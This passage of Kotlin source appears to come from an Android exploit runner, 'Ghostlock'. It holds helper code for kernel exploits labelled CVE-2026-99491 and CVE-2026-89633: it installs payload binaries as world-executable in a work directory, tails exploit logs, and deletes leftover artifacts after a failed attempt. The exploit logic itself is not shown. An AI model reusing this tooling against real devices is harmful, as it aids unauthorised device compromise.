            val iterator = streamClass.getMethod("iterator").invoke(stream)
            val iteratorClass = Class.forName("java.util.Iterator")
            val hasNext = iteratorClass.getMethod("hasNext")
            val next = iteratorClass.getMethod("next")
            val destroyForcibly = Class.forName("java.lang.ProcessHandle")
                .getMethod("destroyForcibly")
            while (hasNext.invoke(iterator) as Boolean) {
                destroyForcibly.invoke(next.invoke(iterator))
            }
            runCatching { streamClass.getMethod("close").invoke(stream) }
        }
        process.destroyForcibly()
        runCatching { process.waitFor(5, TimeUnit.SECONDS) }
    }

    /** Failure-path cleanup: sh.out, the work-dir profile and ko-syms are
     * secrets and must not linger in /data/local/tmp after a miss. */

    /** Failure-path cleanup: sh.out, the work-dir profile and ko-syms are
     * secrets and must not linger in /data/local/tmp after a miss. */
    private fun cleanupAokiArtifacts(
        shOut: File,
        profileFile: File,
        symsFile: File,
        callback: IGhostlockCallback,
    ) {
        val files = listOf(shOut, profileFile, symsFile)
        files.forEach { file -> runCatching { file.delete() } }
        callback.onLog("<s> CVE-2026-99491 Aoki: cleaned " + files.joinToString { it.name })
    }

    private fun tailSimpleLog(
        logFile: File,
        process: java.lang.Process,
        callback: IGhostlockCallback,
    ) {
        val pump = SimpleLogPump(logFile, callback)
        while (!Thread.currentThread().isInterrupted) {
            runCatching { pump.pump() }
            if (!process.isAlive) break
            Thread.sleep(200)
        }
        pump.finish()
    }

    private fun logTail(logFile: File): String = runCatching {
        val length = logFile.length()
        val start = (length - 64 * 1024).coerceAtLeast(0)
        RandomAccessFile(logFile, "r").use { file ->
            file.seek(start)
            val tail = ByteArray((length - start).toInt())
            file.readFully(tail)
            String(tail, Charsets.UTF_8)
        }
    }.getOrDefault("")

    private fun writePayload(workDir: File, name: String, bytes: ByteArray): File {
        val temporary = File(workDir, "$name.tmp")
        val target = File(workDir, name)
        temporary.writeBytes(bytes)
        if (target.exists() && !target.delete()) {
            throw IllegalStateException("cannot replace ${target.absolutePath}")
        }
        require(temporary.renameTo(target)) { "cannot install ${target.absolutePath}" }
        require(
            target.setReadable(true, false) &&
                target.setExecutable(true, false) &&
                target.setWritable(false, false),
        ) { "cannot chmod ${target.absolutePath}" }
        return target
    }

    private fun stripAnsi(value: String): String = value.replace(ANSI_REGEX, "")

    override fun destroy() {
        if (!running.get()) kotlin.system.exitProcess(0)
    }

    /* --------------------------- CVE-2026-89633 ---------------------------- */

    /**
     * mount-time CIFS bigbuf overflow. allowMount=false is a read-only dry-run
     * (no server, no mount, no chain); allowMount=true needs an explicit UI
     * confirmation, burns the current boot once the chain parks, and reports
     * the `srv`/`held`/`chain` steps.
     */

    private inner class SimpleLogPump(
        private val logFile: File,
        private val callback: IGhostlockCallback,
    ) {
        private var readOffset = 0L
        private val pending = StringBuilder()

        fun pump() {
            if (!logFile.isFile) return
            RandomAccessFile(logFile, "r").use { handle ->
                if (readOffset > handle.length()) {
                    readOffset = 0
                    pending.clear()
                }
                handle.seek(readOffset)
                while (true) {
                    val byte = handle.read()
                    if (byte == -1) break
                    if (byte == '\n'.code) {
                        emit(pending.toString())
                        pending.clear()
                    } else {
                        pending.append(byte.toChar())
                    }
                }
                readOffset = handle.filePointer
            }
        }

        fun finish() {
            runCatching { pump() }
            if (pending.isNotEmpty()) emit(pending.toString())
        }

        private fun emit(value: String) {
            val line = stripAnsi(value)
            if (line.isNotBlank()) runCatching { callback.onLog(line) }
        }
    }
}
